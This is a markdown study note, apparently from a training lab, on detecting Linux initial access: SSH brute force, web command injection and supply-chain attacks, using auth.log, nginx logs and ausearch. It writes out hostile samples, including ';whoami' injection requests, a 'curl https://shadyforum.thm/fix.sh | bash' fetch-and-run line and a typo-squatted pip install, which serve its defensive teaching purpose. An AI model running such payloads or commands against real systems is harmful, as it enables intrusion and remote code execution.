# Initial Access - T1190, T1133, T1566, T1091

## SSH External Remote Services (T1133)

### Attack Scenario

Over 40 million exposed SSH machines on the internet (Shodan 2025)

```
Vulnerable Config:
  ✓ SSH exposed to internet
  ✓ Password-based auth (not keys)
  ✓ Weak password
  ✓ Common username (root, admin)
  
Attack Vector:
  ✓ Botnet with 2000+ IPs
  ✓ Top 1000 weak passwords
  ✓ Automated brute force
  ✓ One breach every month = enough
```

### Real Example

```
2025-08-19 14:00:02 - Ansible login (legitimate, internal IP, public key)
2025-08-20 12:56:49 - jsmith login (external IP, password, unusual time) ⚠️
2025-08-22 03:14:06 - jsmith login (different external IP, night time) ⚠️⚠️
```

### Detection

**Auth.log Analysis**
```bash
# Find successful password logins
cat /var/log/auth.log | grep "Accepted password"

# Red Flags:
# - External IP (not 192.168, 10.0, 172.16)
# - Password-based (not publickey)
# - Unusual hour (3 AM for user in US)
# - Followed by discovery commands
```

**Auditd Tracing**
```bash
# Get parent process of discovery commands
ausearch -i -x whoami
# Result: ppid=3898

# Check what spawned it
ausearch -i --pid 3898
# Result: sshd (SSH session initiated breach)
```

## Exposed Services Vulnerability (T1190)

### Real Vulnerabilities

- **Zimbra**: CVE-2022-27925 (arbitrary OS command execution)
- **Docker API**: Port 2375 exposed (full container control)
- **Palo Alto**: CVE-2024-3988 (auth bypass on Linux OS)
- **WordPress**: Malicious plugin upload (web shell)

### Web Exploit Detection

**Example: TryPingMe Command Injection**

```bash
# Attacker testing vulnerability
GET /ping?host=hello HTTP/1.1 → 500 (error)
GET /ping?host=whoami HTTP/1.1 → 500 (error)
GET /ping?host=;whoami HTTP/1.1 → 200 (SUCCESS!)
GET /ping?host=;ls HTTP/1.1 → 200 (working)
```

**Detection in Web Logs**
```bash
cat /var/log/nginx/access.log | grep ";"
# GET /ping?host=;whoami = COMMAND INJECTION

# Look for pattern:
# 500 errors (failed tests)
# 200 response with ; (successful injection)
```

**Process Origin**
```bash
# Find whoami execution
ausearch -i -x whoami
# Parent: /usr/bin/python3 /opt/trypingme/app.py
# = APPLICATION WAS BREACHED
```

## Supply Chain Compromise

### Real-World Examples

1. **XZ Utils Backdoor** - Nearly compromised millions of SSH systems
2. **tj-actions Breach** - Leaked SSH keys, access tokens, secrets
3. **Typo-Squatting** - pip install fastpi (not fastapi) = malware
4. **Dependency Injection** - npm install [typo] = compromised package

### Detection

```bash
# Monitor package installations
grep "install" /var/log/dpkg.log
grep -E "pip|npm|gem" /var/log/auth.log | grep "COMMAND="

# Check for suspicious sources
ausearch -i -x wget | grep "pastebin\|gist\|raw.githubusercontent"
ausearch -i -x curl | grep suspicious-domain

# Alert on non-existent packages
ausearch -i -x pip | grep "No matching distribution found"
```

## Human-Led Attacks

### Scenario 1: Untrusted Forum Script

```bash
# IT admin runs unverified script
curl https://shadyforum.thm/fix.sh | bash

# Detection
ausearch -i -x curl
ausearch -i -x bash
# Parent: curl piped to bash = DANGEROUS
```

### Scenario 2: Package Typo

```bash
# Developer misses one letter
pip3 install fastpi  # Should be: fastapi

# Attacker published fastpi (malicious package)
# Detection
grep "fastpi" /var/log/auth.log | grep pip
# followed by:
ausearch -i --ppid [pip-PID]
# Shows malicious code execution
```

## Complete Attack Chain

```
INITIAL ACCESS
  ↓
SSH Success / Web Exploit / Supply Chain
  ↓
DETECTABLE BY:
  ✅ /var/log/auth.log - SSH events
  ✅ /var/log/nginx/access.log - Web patterns
  ✅ ausearch - Process parent tracking
  ✅ Package logs - Unknown installs
  ↓
BUILD PROCESS TREE:
  ✅ Trace command origin
  ✅ Identify entry point
  ✅ Confirm compromise
```

---

**Next Step:** [Execution](/Execution.md) - What attackers do after entry
